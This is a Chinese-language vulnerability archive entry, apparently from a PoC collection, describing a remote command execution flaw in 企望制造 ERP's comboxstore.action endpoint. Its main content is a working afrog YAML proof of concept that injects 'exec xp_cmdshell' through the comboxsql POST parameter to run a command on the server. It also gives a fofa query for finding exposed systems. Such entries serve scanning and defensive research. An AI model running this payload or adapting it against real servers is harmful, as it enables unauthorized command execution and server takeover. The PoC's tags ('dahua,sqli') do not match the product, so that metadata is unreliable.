---
title: 'qiwang-erp-comboxstore-rce: 企望制造 ERP comboxstore.action 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 企望制造ERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qiwang-erp-comboxstore-rce.yaml
biupoc_url: https://poc.biu.life/ti/-MwQoDlfLgSFjgrs8D1d-UVTlp2OlLaYpN4aZVbuO0mfY6-5aFJwmbIN3J76YXl-xpp9AH50B18VNaUl7LgFKpWnphcSoBWCtjcTmuEc5uNtjskMpGc_BSkP8Xa48Mx_3XrnTG5ASHdgLw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BC%81%E6%9C%9B%E5%88%B6%E9%80%A0-ERP-comboxstore.action-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/657269281
- https://m.10100.com/article/55862731
- https://developer.aliyun.com/article/1332123
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.13/%E4%BC%81%E6%9C%9B%E5%88%B6%E9%80%A0ERP_comboxstore.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/2184033.html
- https://cn-sec.com/archives/2150767.html
- https://github.com/gallopsec/Hope_Erp
- https://cn-sec.com/archives/2038791.html
- https://cn-sec.com/archives/2051455.html
---

# qiwang-erp-comboxstore-rce: 企望制造 ERP comboxstore.action 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-MwQoDlfLgSFjgrs8D1d-UVTlp2OlLaYpN4aZVbuO0mfY6-5aFJwmbIN3J76YXl-xpp9AH50B18VNaUl7LgFKpWnphcSoBWCtjcTmuEc5uNtjskMpGc_BSkP8Xa48Mx_3XrnTG5ASHdgLw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：企望制造ERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

企望制造 ERP comboxstore.action接口存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，执行任意命令fofa: title="企望制造ERP系统"

## PoC

```yaml
id: qiwang-erp-comboxstore-rce

info:
  name: 企望制造 ERP comboxstore.action 远程命令执行漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    企望制造 ERP comboxstore.action接口存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限，执行任意命令
    fofa: title="企望制造ERP系统"
  tags: dahua,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: POST
      path: /mainFunctions/comboxstore.action
      body: comboxsql=exec%20xp_cmdshell%20'type%20C:\Windows\Win.ini'
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_qiwang-erp-comboxstore-rce-企望制造-erp-comboxstore-action-远程命令执行漏洞.yaml`](../../pocs/2025/2025_qiwang-erp-comboxstore-rce-企望制造-erp-comboxstore-action-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qiwang-erp-comboxstore-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E4%BC%81%E6%9C%9B%E5%88%B6%E9%80%A0-ERP-comboxstore.action-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/657269281
- https://m.10100.com/article/55862731
- https://developer.aliyun.com/article/1332123
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.13/%E4%BC%81%E6%9C%9B%E5%88%B6%E9%80%A0ERP_comboxstore.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/2184033.html
- https://cn-sec.com/archives/2150767.html
- https://github.com/gallopsec/Hope_Erp
- https://cn-sec.com/archives/2038791.html
- https://cn-sec.com/archives/2051455.html
